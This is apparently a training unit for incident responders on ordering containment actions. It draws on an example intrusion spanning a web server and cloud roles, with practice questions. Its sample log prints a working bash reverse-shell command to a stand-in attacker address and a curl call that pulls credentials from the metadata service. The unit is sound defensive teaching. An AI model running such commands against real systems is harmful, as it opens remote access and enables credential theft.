## Sequencing the Containment Plan

### Advance Organizer

**Where you are:** Chapter 8, Containment, Eradication, and Recovery Decisions. You can already choose individual containment actions. This unit is about **what order** to run them in and **when** to start.

**Prerequisite refreshers:**

- **Host containment options (ch08.it03):** network isolation, process suspension, process termination and disk snapshots each stop or preserve different things, and each has side effects.
- **Containing stolen cloud credentials (ch08.it04):** deactivating a long-term key, revoking sessions by issue time and cutting off the credential source close three different things.

**The problem:** an intruder rarely has just one way in. Each one is a **foothold**, meaning any place or secret from which the attacker can still act. Some footholds can create others. If you close them in the wrong order, the attacker rebuilds what you just closed.

> [!question] Entry Prediction  
> At 09:15Z you see that an attacker, using a temporary session of a role called `deploy-role`, created a new long-term access key at 09:08Z. A colleague says, "Delete that new key right now." The `deploy-role` session is still valid. What can happen in the next minute?

> [!check]- Answer & Why  
> The attacker can simply create **another** key, because the session that made the first one still works and still has permission to make keys. You removed the product but left the maker. You may also have shown the attacker that you noticed them, so they may hurry or create a quieter way back in.

---

### Concrete-to-Abstract Model

#### The raw records

A web server, `web-01`, is under active intrusion. It is now 09:15Z. Records are trimmed to the important fields, and key IDs are shortened to readable labels.

**Web server log and Linux records:**

```text
08:57:58Z web   POST /upload.php  src=203.0.113.50  status=200
08:58:01Z web   GET  /uploads/avatar.php            status=200
08:58:02Z ebpf  exec pid=4102 ppid=811(php-fpm) user=www-data auid=unset
                argv="bash -c 'bash -i >& /dev/tcp/203.0.113.50/443 0>&1'"
08:58:40Z audit write /var/spool/cron/crontabs/www-data  exe=/usr/bin/crontab
                (file content: restart the same shell every 5 minutes)
08:59:15Z ebpf  connect pid=4151 ppid=4102 exe=curl dst=169.254.169.254:80
```

The last line is a request to the **instance metadata service**, the local address where a virtual machine collects its role's temporary credentials.

**Egress flow record:**

```text
start=08:58:03Z src=10.0.1.15:51044 dst=203.0.113.50:443
bytes_out=18400 bytes_in=3100 tls_handshake=none state=open
```

Port 443 usually carries encrypted web traffic, but there is no TLS handshake here. The port number alone told you nothing.

**Cloud audit trail:**

```text
09:03:11Z GetCallerIdentity key=ASIA-W1 (web-app-role) ip=198.51.100.23
09:05:47Z AssumeRole        key=ASIA-W1 -> deploy-role  issued=ASIA-D1
09:08:20Z CreateAccessKey   key=ASIA-D1  user=ci-backup  issued=AKIA-C1
09:10:02Z AssumeRole        key=AKIA-C1 -> deploy-role  issued=ASIA-D2
```

#### From records to a map

**Root cause versus entry point (ch04.it06):** the *entry point* is `/upload.php`. The *root cause* is that the server accepts a script as an upload and then runs it. The role's permission to assume `deploy-role` is a second weakness that widened the blast radius.

Now draw an arrow from X to Y when **X can create or restore Y**. A solid arrow was observed ("did"). A dashed arrow is possible but not yet seen ("can").

```mermaid
flowchart LR
    U["U: upload flaw"] -->|did| S["S: reverse shell on web-01"]
    S -->|did| C["C: cron entry"]
    C -.->|can| S
    S -->|did| W["W: web-app-role credentials"]
    W -->|did| D["D: deploy-role sessions"]
    D -->|did| K["K: ci-backup access key"]
    K -->|did| D
```

Two **loops** appear, where each member can restore the other:

- **Host loop:** the shell wrote the cron entry, and the cron entry restarts the shell.
- **Cloud loop:** a `deploy-role` session made the key, and the key obtained a new `deploy-role` session.

#### The invariants

**Action dependency order** means ordering your actions by these arrows. Two facts drive it:

1. **Closing a maker does not close what it already made.** Turning off `AKIA-C1` leaves `ASIA-D2` working.
2. **Closing a made thing does not stick while its maker is open.** Remove the shell, and cron brings it back.

So you close the maker **no later than** the thing it makes, and you still close the thing itself.

A loop has no "first" member. It needs a **coordinated cutover**: you prepare all the changes in advance, then apply them in one quick burst so the attacker has no working interval between them. A single control that covers several footholds at once, such as host network isolation, makes the burst smaller.

#### Watch longer, or act now?

**Watch longer versus act now** is the choice between delaying containment to learn more and cutting access with what you already know.

```mermaid
flowchart TD
    A{"Is the intrusion real?"} -->|Unsure| B["Run a query that could disprove it"]
    B -->|Still holds| C
    B -->|Disproved| X["Close as false positive"]
    A -->|Yes| C{"Can serious harm happen while waiting?"}
    C -->|Yes| N["Act now on known paths"]
    C -->|No| D{"Can you see what the attacker does?"}
    D -->|No| N
    D -->|Yes| E{"Would waiting answer a question that changes the plan?"}
    E -->|No| N
    E -->|Yes| F["Watch with a tripwire and a stop time"]
    F -->|Either is reached| N
```

A **tripwire** is an observation you decide on in advance that ends the watching at once.

Three earlier ideas feed this choice:

- **Precision:** if a rule's alerts are right only 1 time in 5, isolating on the alert alone disrupts a healthy server 4 times in 5. Confirm first.
- **Pipeline lag and delivery delay:** if records arrive 6 minutes late, you are watching the past, not the attacker.
- **Coverage gaps:** you cannot "watch" a host or service that sends you nothing.

---

### Worked -> Faded Practice + Misconception Repair

#### Worked example: the `web-01` plan

**Step 1: Decide whether to act now.** The evidence is strong: linked records from the host, network and cloud agree. The attacker is changing the account and already used the new key. Serious harm is possible while you wait, so **act now**.

**Step 2: Run one short scoping query.** Search for every change made by `ASIA-W1`, `ASIA-D1`, `AKIA-C1` and `ASIA-D2`. In this scenario the only change is the `CreateAccessKey` event.

*Why:* a missed foothold would break the cutover. This query takes minutes and can change the plan. *Gap statement:* the newest events may not have been delivered yet.

**Step 3: Write the whole burst before running any of it.** Use a responder account the attacker has not touched.

```text
# Before the burst: seconds, not minutes
1  save web-01 process list and live connections   # isolation changes these
# The burst
2  suspend PID 4102 and its children               # keeps their memory
3  isolate web-01 at the network level             # covers U, S and C's way out
4  attach deny-everything policy to deploy-role    # covers old AND new sessions
5  deactivate key AKIA-C1
6  revoke web-app-role sessions issued before now  # "now" is after line 3
# After the burst: no longer racing
7  capture memory, then snapshot the disk
8  end the suspended processes, remove the cron entry
9  fix the upload flaw before web-01 serves traffic again
```

**Step 4: Check the reasoning behind the order.**

| Choice | Causal reason |
| --- | --- |
| Line 1 comes first | Volatile evidence (ch08.it02): isolation destroys live connection state. |
| Line 3 comes before line 6 | A connected host could collect fresh credentials issued *after* your revocation time, and the attacker could use them. |
| Line 4 uses a deny policy | It applies to sessions that `AKIA-C1` might create mid-burst, so the cloud loop cannot restart. |
| Line 5 is still needed | The deny covers `deploy-role` only. The key belongs to a user with its own permissions. |
| Line 8 waits | The attacker is already cut off, so cleanup can follow evidence capture. |

**Side effects to announce:** legitimate deployments stop (line 4), `web-01` stops serving users (line 3), and other servers sharing `web-app-role` lose access until they receive fresh credentials (line 6).

Check line 3 carefully in real environments. Some cloud firewall rule changes block new connections but leave already-open ones alive.

#### Faded practice: you finish the order

A developer's long-term key leaked. It is 10:10Z.

```text
10:02:10Z AssumeRole             key=AKIA-A (user dev-ana) -> admin-ops  issued=ASIA-M
10:06:31Z UpdateAssumeRolePolicy key=ASIA-M  role=report-role  added trust: outside account
10:07:02Z AssumeRole             outside account -> report-role  issued=ASIA-R
```

A **trust policy** states who may assume a role. `admin-ops` can also create access keys. `report-role` can only read reports.

> [!question] Faded Step  
> One action is filled in. Place the other three: **revoke `report-role` sessions**, **remove the added trust**, and **deactivate `AKIA-A`**. Give a reason for each position.
>
| Order | Action | Reason |
| --- | --- | --- |
| 1 (burst) | Deny everything on `admin-ops` | Stops the session that edits trust policies and can create keys |
| 1 (burst) | ______ | ______ |
| 2 | ______ | ______ |
| 3 | ______ | ______ |

> [!check]- Answer & Why
>
| Order | Action | Reason |
| --- | --- | --- |
| 1 (burst) | Deny everything on `admin-ops` | Stops the maker of the backdoor |
| 1 (burst) | Deactivate `AKIA-A` | Stops the leaked key from being used for anything else |
| 2 | Remove the added trust | It now stays removed, because nothing the attacker holds can add it back |
| 3 | Revoke `report-role` sessions issued before now | The outside account can no longer get a newer session |
>
> Revoking first would fail: the outside account could assume `report-role` again and receive a session issued after your cutoff. Removing the trust alone would also fail, because `ASIA-R` already exists.
>
> Also search for keys or roles created with `ASIA-M`. "Can create keys" is a dashed arrow until the records answer it. The root cause (how the key leaked) still needs fixing.

#### Misconception repair

**"Contain each foothold the moment you find it."** Trace it on `web-01`:

- You see the shell and kill it. Its memory is lost, and cron can restart it within 5 minutes.
- You see `AKIA-C1` and disable it. `ASIA-D1` can create a second key.
- Each partial action can tell the attacker which footholds you know about.

Finding order is just the order of your investigation. It says nothing about which foothold creates which.

**"Contain nothing until scoping is complete."** Scoping can never prove that nothing is left, since logs have gaps and delays. Meanwhile the attacker keeps acting. Scope the questions that could **change the plan**, and stop when the harm from waiting outweighs what the answer is worth.

Three related shortcuts also fail:

| Shortcut | Why it fails |
| --- | --- |
| "Power off the host first" | Memory is lost, and credentials already copied off the host keep working. |
| "Block the attacker's IP" | The shell and the API calls already use different addresses. Addresses are cheap to change (low on the Pyramid of Pain). |
| "Collect more logs, then decide" | More volume without matching fields, join keys and a baseline does not answer a specific question. |

---

### Exit Check (Production & Transfer)

> [!question] 1. Explain the cause  
> A teammate deactivates a leaked long-term key at 14:00Z. At 14:05Z the attacker is still making API calls. Explain how, and state what to close.

> [!check]- Answer & Why  
> Temporary credentials obtained with the key before 14:00Z stay valid until they expire. Closing the maker did not close what it made. Follow the issued-key links to find those sessions, then deny or revoke them. Also check whether the key or its sessions created other keys, users or trust changes. Audit delivery delay can make a 13:59 action look late, so compare **event time**, not arrival time.

> [!question] 2. New case: order and justify  
> On a Linux database server, an attacker is logged in as root over SSH and is uploading a database dump. A systemd service they installed re-adds their SSH key every minute. How they first got root is unknown. Act or watch? In what order?

> [!check]- Answer & Why  
> **Act now**, because data is leaving.
>
> 1. Quickly record processes, sessions and live connections.
> 2. Suspend the dump and upload processes, and isolate the server. Isolation covers the session, the upload and the key login together.
> 3. Capture memory, then snapshot the disk.
> 4. Stop and disable the service **before** removing the SSH key, or the service restores it.
> 5. End the attacker's session, then remove the key.
>
> The session, service and key form a loop: root can reinstall the service, the service restores the key, and the key opens a session. The unknown root cause does not justify delay, but it must be found before the server is reconnected.

> [!question] 3. Transfer: does the answer change?  
> An unfamiliar program on a test machine makes one HTTPS connection every 6 hours. The machine holds no real data, has no cloud role and cannot reach internal systems. Host and network coverage are complete. You do not know whether other machines run it. Act or watch? What single new fact would reverse your choice?

> [!check]- Answer & Why  
> **Watching for a limited period is defensible.** Harm is limited, you can see its behavior, and watching may reveal commands or destinations that help you find other affected machines. Search other hosts now for the same behavior and file hash, without assuming a renamed copy will match the hash.
>
> Write the limits down as a rule before you start:
>
> 
>
```yaml
entity: test machine + process (PID and start time)
end_watch_if_any:
  - it starts a child process
  - it connects to a second destination
  - one connection uploads more than 1 MB
stop_time: 24 hours from now
```
>
> The 1 MB and 24 hour values are example choices for this case, not standards. A 24 hour window covers about four 6-hour check-ins.
>
> **Reversing fact:** for example, the machine can read a production database. Serious harm is then possible while you wait, so you act now.

---

### Retention Anchors

**Core primitives**

- **Action dependency order:** order containment by which foothold can create which.
- **Coordinated cutover:** prepare first, then close interdependent footholds in one burst.
- **Watch longer versus act now:** waiting must buy an answer that changes the plan.

**Causal edges**

- Open maker → closed foothold comes back.
- Closed maker → things it already made still work.
- Host still connected → fresh role credentials can outlast an earlier revocation time.
- Action that destroys state → capture that state first.

**Boundary conditions**

- Draw arrows from what access **can** do, not only from what it did.
- Watch only with limited harm, real visibility, a useful question, a tripwire and a stop time.
- Containment stops the attacker's access. It does not by itself fix the root cause.
- A cutover covers only the footholds you know about, so state your gaps.
